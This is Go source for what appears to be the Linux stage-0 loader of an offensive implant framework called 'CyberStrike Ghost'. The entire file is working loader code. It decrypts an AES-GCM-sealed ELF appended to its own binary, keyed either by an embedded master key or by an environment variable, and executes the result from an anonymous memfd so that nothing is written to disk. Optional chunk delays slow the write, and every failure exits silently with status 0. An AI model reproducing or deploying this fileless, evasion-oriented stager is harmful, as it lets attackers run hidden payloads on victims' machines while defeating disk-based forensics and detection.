//go:build linux && amd64

// CyberStrike Ghost Linux memfd ELF loader (Stage-0 equivalent).
//
// The wrapper PE/ELF chain for Windows maps Stage-1 and reflectively loads the
// core PE in-process. On Linux the equivalent no-disk staging uses a memfd:
// the loader decrypts the appended sealed Rust core ELF and executes it from
// an anonymous memory-backed file descriptor via /proc/self/fd/N. No temporary
// file is ever written to the filesystem.
package main

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/sha256"
	"encoding/binary"
	"encoding/hex"
	"errors"
	"os"
	"strconv"
	"time"

	"golang.org/x/sys/unix"
)

const (
	headerSize     = 56
	footerSize     = 32
	pkgMagic       = "CSGHOST1"
	footerMagic    = "CSGHOSTF"
	pkgVersion     = uint32(1)
	aadCore        = "cyberstrike:stage2"
	keyBindingPref = "cyberstrike-ghost-key-v1|"
	coreKeyLabel   = "cyberstrike/ghost/core/v1"
	dripChunkBytes = 64 * 1024
	maxCoreBytes   = 192 << 20
	flagLinuxMemfd = uint32(1)
)

// Populated by internal/ghostbuild via -ldflags -X.
var (
	embeddedMasterKeyHex string
	envBindName          string
	dripDelayMsText      = "0"
)

func deriveKey(master []byte, label string) []byte {
	h := sha256.New()
	h.Write([]byte(label))
	h.Write([]byte{0})
	h.Write(master)
	return h.Sum(nil)
}

func deriveEnvMaster(name, value string) []byte {
	sum := sha256.Sum256([]byte(keyBindingPref + name + "|" + value))
	return sum[:]
}

func zeroBytes(b []byte) {
	for i := range b {
		b[i] = 0
	}
}

func parseFooter(tail []byte) (uint64, uint64, error) {
	if len(tail) != footerSize || string(tail[0:8]) != footerMagic {
		return 0, 0, errors.New("missing Ghost footer")
	}
	off := binary.LittleEndian.Uint64(tail[8:16])
	size := binary.LittleEndian.Uint64(tail[16:24])
	ver := binary.LittleEndian.Uint32(tail[24:28])
	if ver != pkgVersion || size < headerSize || size > 256<<20 {
		return 0, 0, errors.New("invalid Ghost package footer")
	}
	return off, size, nil
}

func decryptCore(pkg []byte) ([]byte, error) {
	if len(pkg) < headerSize || string(pkg[0:8]) != pkgMagic || binary.LittleEndian.Uint32(pkg[8:12]) != pkgVersion {
		return nil, errors.New("invalid Ghost package header")
	}
	flags := binary.LittleEndian.Uint32(pkg[12:16])
	stage1Off := binary.LittleEndian.Uint64(pkg[16:24])
	stage1Len := binary.LittleEndian.Uint64(pkg[24:32])
	coreOff := binary.LittleEndian.Uint64(pkg[32:40])
	coreLen := binary.LittleEndian.Uint64(pkg[40:48])
	if flags != flagLinuxMemfd || stage1Off != 0 || stage1Len != 0 || coreOff != headerSize ||
		coreLen <= 28 || coreLen > maxCoreBytes || coreOff+coreLen > uint64(len(pkg)) {
		return nil, errors.New("invalid Linux Ghost package layout")
	}
	var master []byte
	if envBindName != "" {
		value := os.Getenv(envBindName)
		if value == "" {
			return nil, errors.New("environment binding missing")
		}
		master = deriveEnvMaster(envBindName, value)
	} else {
		if len(embeddedMasterKeyHex) != 64 {
			return nil, errors.New("embedded master key missing")
		}
		decoded, err := hex.DecodeString(embeddedMasterKeyHex)
		if err != nil || len(decoded) != 32 {
			return nil, errors.New("invalid embedded master key")
		}
		master = decoded
	}
	defer zeroBytes(master)
	key := deriveKey(master, coreKeyLabel)
	defer zeroBytes(key)
	blob := pkg[coreOff : coreOff+coreLen]
	nonce := blob[:12]
	tag := blob[12:28]
	ct := blob[28:]
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return nil, err
	}
	sealed := make([]byte, 0, len(ct)+len(tag))
	sealed = append(sealed, ct...)
	sealed = append(sealed, tag...)
	plain, err := gcm.Open(nil, nonce, sealed, []byte(aadCore))
	if err != nil {
		return nil, errors.New("core authentication failed")
	}
	if len(plain) < 64 || plain[0] != 0x7f || plain[1] != 'E' || plain[2] != 'L' || plain[3] != 'F' {
		zeroBytes(plain)
		return nil, errors.New("decrypted core is not an ELF image")
	}
	return plain, nil
}

func execMemfd(core []byte) error {
	fd, err := unix.MemfdCreate("ghost-core", 0)
	if err != nil {
		return err
	}
	dripMs, _ := strconv.Atoi(dripDelayMsText)
	if dripMs < 0 {
		dripMs = 0
	}
	if dripMs > 1000 {
		dripMs = 1000
	}
	off := 0
	for off < len(core) {
		end := off + dripChunkBytes
		if end > len(core) {
			end = len(core)
		}
		if _, err := unix.Write(fd, core[off:end]); err != nil {
			_ = unix.Close(fd)
			return err
		}
		off = end
		if off < len(core) && dripMs > 0 {
			time.Sleep(time.Duration(dripMs) * time.Millisecond)
		}
	}
	zeroBytes(core)
	if err := unix.Fchmod(fd, 0o700); err != nil {
		_ = unix.Close(fd)
		return err
	}
	path := "/proc/self/fd/" + strconv.Itoa(fd)
	return unix.Exec(path, os.Args, os.Environ())
}

func run() error {
	self, err := os.Executable()
	if err != nil {
		return err
	}
	f, err := os.Open(self)
	if err != nil {
		return err
	}
	defer f.Close()
	st, err := f.Stat()
	if err != nil {
		return err
	}
	size := st.Size()
	if size < int64(headerSize+footerSize) {
		return errors.New("wrapper too small")
	}
	tail := make([]byte, footerSize)
	if _, err := f.ReadAt(tail, size-int64(footerSize)); err != nil {
		return err
	}
	pkgOff, pkgSize, err := parseFooter(tail)
	if err != nil {
		return err
	}
	if pkgOff+pkgSize != uint64(size-footerSize) || pkgOff < 64 || pkgSize > 256<<20 {
		return errors.New("package does not match wrapper size")
	}
	pkg := make([]byte, pkgSize)
	if _, err := f.ReadAt(pkg, int64(pkgOff)); err != nil {
		return err
	}
	core, err := decryptCore(pkg)
	if err != nil {
		return err
	}
	return execMemfd(core)
}

func main() {
	// Packaged Ghost failures (environment binding mismatch, tampering, bad
	// package) exit silently like the Windows Stage-0/Stage-1 chain.
	_ = run()
	os.Exit(0)
}
